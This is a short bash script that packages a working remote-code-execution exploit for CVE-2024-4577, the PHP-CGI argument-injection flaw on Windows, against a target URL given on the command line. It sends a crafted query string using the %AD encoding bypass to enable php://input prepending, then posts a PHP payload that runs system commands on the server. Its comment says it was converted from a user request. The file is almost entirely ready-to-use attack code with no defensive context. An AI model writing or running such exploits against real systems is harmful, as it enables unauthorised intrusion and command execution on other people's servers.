#!/bin/bash
# Converted from user request for CVE-2024-4577
# Usage: ./cve2024.sh http://target:port

echo "Using ./bin/httpie.exe to run CVE-2024-4577 exploit..."
# Note: The query string contains %AD which is essential for the exploit (Windows encoding bypass)
./bin/httpie.exe POST "$1/php-cgi/php-cgi.exe?%ADd+disable_functions%3d%26+%ADd+cgi.force_redirect%3d0+%ADd+cgi.redirect_status_env+%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input" --data "<?php system('whoami & dir'); die(); ?>"
